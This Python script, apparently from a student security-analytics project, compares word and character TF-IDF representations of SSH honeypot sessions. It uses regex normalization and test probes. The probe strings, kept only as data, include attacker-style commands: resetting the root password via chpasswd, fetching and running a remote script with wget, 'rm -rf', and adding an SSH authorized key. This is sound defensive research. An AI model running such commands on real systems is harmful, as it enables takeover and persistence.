"""Section 1, Task 4: compare numerical representations of shell sessions.

Design: {word, character} features x {raw, normalized} text, all TF-IDF, plus a
word-count baseline. Word features use the Task 3 shell-aware tokenizer.
This continues Text_Representations_with_raw_normalized.ipynb (Narges), which compares
binary, count and TF-IDF weighting of word features; here the features and the text change.
Labels are never used here.

Run from the repository root:  python -m src.sec1.representations
"""
import re

import matplotlib.pyplot as plt
import numpy as np
import pandas as pd
from sklearn.feature_extraction.text import CountVectorizer, TfidfVectorizer

from src.config import FIGURES_SEC1_DIR, PROCESSED_DATA_DIR, RANDOM_SEED
from src.data_loader import load_ssh_dataset

OUTPUT_FIG_DIR = FIGURES_SEC1_DIR / "task4_representations"
OUTPUT_DATA_DIR = PROCESSED_DATA_DIR / "task4_representations"

SAMPLE_SIZE = 30_000   # character n-grams on all raw text would need billions of n-grams
N_PAIRS = 2_000
TRAIN_FRACTION = 0.7   # earliest 70% of the sample, used for the unseen-feature check

# Ordered masking rules. Credentials and payloads come before the generic number
# rule, which would otherwise break them into pieces. Placeholders avoid shell
# metacharacters, so the Task 3 tokenizer keeps each one inside a single token.
NORMALIZATION_RULES = [
    # echo -e "old\nnew\nnew" | passwd      and      echo "user:pass" | chpasswd
    # The tempered dot allows ; and " inside a password but never crosses into another echo.
    ("credentials",
     re.compile(r'(\becho\s+(?:-e\s+)?)"(?:(?!\becho\s).)*?"(\s*\|\s*(?:ch)?passwd\b)', re.S),
     r"\1__CRED__\2"),
    # echo "user password" > /tmp/up.txt
    ("credentials_file",
     re.compile(r'(\becho\s+)"(?:(?!\becho\s).)*?"(\s*>\s*/tmp/up\.txt)', re.S),
     r"\1__CRED__\2"),
    ("url", re.compile(r"\b(?:https?|ftp|tftp)://[^\s;|&\"'<>)]+", re.I), "__URL__"),
    ("ip", re.compile(r"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?::\d{1,5})?(?![\d.])"), "__IP__"),
    # Byte strings such as \x7f\x45\x4c\x46
    ("hex_bytes", re.compile(r"(?:\\+x[0-9a-fA-F]{1,2}){2,}"), "__HEX__"),
    # Encoded payloads and keys: 40+ characters from the base64 alphabet, including a letter
    ("blob",
     re.compile(r"(?<![^\s\"'=(])(?=[^\s\"']*[A-Za-z])[A-Za-z0-9+=\\_\-]*(?:[A-Za-z0-9+/=]{40,})[A-Za-z0-9+/=]*"),
     "__BLOB__"),
    # Random applet name used as a probe: /bin/busybox SAEMW
    ("busybox_probe", re.compile(r"(busybox\s+)[A-Z]{4,10}\b"), r"\1__RAND__"),
    # Random file names such as ~/5ur8lzopxkwpndlmqd1j2sauq
    ("random_name",
     re.compile(r"(?<![A-Za-z0-9_.\-])(?=(?:[A-Za-z]*\d+[A-Za-z]+){2})[A-Za-z0-9]{12,}(?![A-Za-z0-9_.\-])"),
     "__RAND__"),
    # Remaining numbers, except file descriptors (2>, >&1) and names like base64, md5sum, sha256sum
    ("number", re.compile(r"(?<!\d)(?<!base)(?<!md)(?<!sha)(?<!>&)\d+(?![\d>])"), "__N__"),
]
_SPACES = re.compile(r"\s+")


def normalize_session(text: str) -> str:
    """Mask values that change between runs of one script; keep commands, flags, paths and case."""
    for _, pattern, replacement in NORMALIZATION_RULES:
        text = pattern.sub(replacement, text)
    return _SPACES.sub(" ", text).strip()


def build_vectorizers() -> dict:
    """Return {name: (text column, unfitted vectorizer)}."""
    from src.sec1.shell_tokenization import shell_tokenize  # Task 3

    word = dict(tokenizer=shell_tokenize, token_pattern=None, lowercase=False)
    char = dict(analyzer="char", ngram_range=(3, 5), lowercase=False)
    return {
        "word count, raw (baseline)": ("raw", CountVectorizer(**word)),
        "word TF-IDF, raw": ("raw", TfidfVectorizer(**word)),
        "word TF-IDF, normalized": ("normalized", TfidfVectorizer(**word)),
        "char TF-IDF, raw": ("raw", TfidfVectorizer(**char)),
        "char TF-IDF, normalized": ("normalized", TfidfVectorizer(**char)),
    }


def row_cosine(A, B) -> np.ndarray:
    """Cosine similarity between matching rows of two sparse matrices."""
    dot = np.asarray(A.multiply(B).sum(axis=1)).ravel()
    norm = np.sqrt(np.asarray(A.multiply(A).sum(axis=1)).ravel()
                   * np.asarray(B.multiply(B).sum(axis=1)).ravel())
    return np.divide(dot, norm, out=np.zeros_like(dot, dtype=float), where=norm > 0)


def sample_pairs(templates: pd.Series, rng) -> tuple[np.ndarray, np.ndarray]:
    """Random row pairs whose normalized texts are equal, and pairs whose texts differ.

    Equal normalized texts give cosine 1 for the normalized representations by
    construction, so that value is a reference point and not evidence of quality.
    """
    codes = templates.factorize()[0]
    same, different = [], []
    while len(same) < N_PAIRS or len(different) < N_PAIRS:
        i, j = rng.integers(len(codes), size=2)
        if i == j:
            continue
        target = same if codes[i] == codes[j] else different
        if len(target) < N_PAIRS:
            target.append((i, j))
    return np.array(same), np.array(different)


# Controlled edits: which changes does each representation notice?
PROBES = [
    ("new password", 'echo "root:abcXYZ123456" | chpasswd | bash ; uname -a ;',
     'echo "root:Qw8rTz55kLmN" | chpasswd | bash ; uname -a ;'),
    ("new server IP", "cd /tmp ; wget http://10.1.2.3/x.sh ; sh x.sh ;",
     "cd /tmp ; wget http://172.16.9.8/x.sh ; sh x.sh ;"),
    ("file mode 777 to 400", "cd /tmp ; chmod 777 x.sh ; sh x.sh ;",
     "cd /tmp ; chmod 400 x.sh ; sh x.sh ;"),
    ("path variant", "/bin/busybox wget ; /bin/cat /proc/mounts ;",
     "/usr/bin/busybox wget ; /usr/bin/cat /proc/mounts ;"),
    ("case of a flag", "ls -r /tmp ; uname -a ;", "ls -R /tmp ; uname -a ;"),
    ("command order", "wget x.sh ; chmod +x x.sh ; rm -rf /tmp/a ;",
     "rm -rf /tmp/a ; chmod +x x.sh ; wget x.sh ;"),
    ("> becomes >>", "echo key > .ssh/authorized_keys ;", "echo key >> .ssh/authorized_keys ;"),
]


def plot_comparison(summary: pd.DataFrame, out_path) -> None:
    fig, axes = plt.subplots(1, 3, figsize=(15, 4), sharey=True)
    y = np.arange(len(summary))
    axes[0].barh(y, summary["features"], color="#4C72B0")
    axes[0].set_xscale("log")
    axes[0].set_xlabel("Vocabulary size (log scale)")
    axes[1].barh(y, summary["unseen_later_pct"], color="#DD8452")
    axes[1].set_xlabel("Distinct features per later session\nnot seen in the earlier 70% (%)")
    axes[2].barh(y - 0.2, summary["cosine_same_template"], height=0.4, label="same template", color="#55A868")
    axes[2].barh(y + 0.2, summary["cosine_different_template"], height=0.4, label="different template", color="#C44E52")
    axes[2].set_xlabel("Mean cosine similarity of session pairs\n(same template = 1 by construction for normalized text)")
    axes[2].legend(loc="upper center", bbox_to_anchor=(0.5, 1.16), ncol=2, frameon=False)
    axes[0].set_yticks(y, summary.index)
    axes[0].invert_yaxis()
    for ax in axes:
        ax.spines[["top", "right"]].set_visible(False)
    fig.tight_layout()
    fig.savefig(out_path, dpi=150)
    plt.close(fig)


def main() -> None:
    OUTPUT_FIG_DIR.mkdir(parents=True, exist_ok=True)
    OUTPUT_DATA_DIR.mkdir(parents=True, exist_ok=True)

    df = load_ssh_dataset(add_binary_intents=False)
    sample = (df.sample(n=min(SAMPLE_SIZE, len(df)), random_state=RANDOM_SEED)
              .sort_values(["first_timestamp", "session_id"]).reset_index(drop=True))
    texts = pd.DataFrame({"raw": sample["full_session"],
                          "normalized": sample["full_session"].map(normalize_session)})
    cut = int(len(texts) * TRAIN_FRACTION)
    same, different = sample_pairs(texts["normalized"], np.random.default_rng(RANDOM_SEED))

    rows, probe_rows = [], []
    for name, (column, vectorizer) in build_vectorizers().items():
        X = vectorizer.fit_transform(texts[column]).tocsr()
        present = X > 0
        document_frequency = np.asarray(present.sum(axis=0)).ravel()
        seen_early = np.asarray(present[:cut].sum(axis=0)).ravel() > 0
        later = present[cut:]
        unseen = 1 - (later @ seen_early.astype(float)) / np.asarray(later.sum(axis=1)).ravel()
        rows.append({
            "representation": name,
            "features": X.shape[1],
            "features_in_one_session_pct": 100 * (document_frequency == 1).mean(),
            "nonzeros_per_session": X.nnz / X.shape[0],
            "unseen_later_pct": 100 * unseen.mean(),
            "cosine_same_template": row_cosine(X[same[:, 0]], X[same[:, 1]]).mean(),
            "cosine_different_template": row_cosine(X[different[:, 0]], X[different[:, 1]]).mean(),
        })
        # Probes use their own vocabulary, so an edit is not hidden by being out of vocabulary.
        prepare = normalize_session if column == "normalized" else str
        a, b = ([prepare(p[k]) for p in PROBES] for k in (1, 2))
        P = CountVectorizer(**{k: v for k, v in vectorizer.get_params().items()
                               if k in CountVectorizer().get_params() and k != "dtype"}).fit_transform(a + b).tocsr()
        probe_rows.append(pd.Series(row_cosine(P[:len(a)], P[len(a):]), index=[p[0] for p in PROBES], name=name))
        print(f"done: {name}", flush=True)

    summary = pd.DataFrame(rows).set_index("representation")
    # TF-IDF weighting does not change probe conclusions, so counts are reported once per feature set.
    probes = pd.DataFrame(probe_rows).drop(index="word count, raw (baseline)").T
    probes.columns = [c.replace(" TF-IDF", "") for c in probes.columns]

    summary.to_csv(OUTPUT_DATA_DIR / "representation_summary.csv")
    probes.to_csv(OUTPUT_DATA_DIR / "probe_similarities.csv")
    plot_comparison(summary, OUTPUT_FIG_DIR / "representation_comparison.png")

    pd.set_option("display.width", 200, "display.max_columns", 20)
    print(f"\nSample: {len(texts):,} of {len(df):,} sessions, "
          f"{texts['raw'].nunique():,} raw texts, {texts['normalized'].nunique():,} normalized texts")
    print(summary.round(3).to_string())
    print("\nCount cosine similarity after one controlled edit (1.000 = edit is invisible)")
    print(probes.round(3).to_string())


if __name__ == "__main__":
    main()
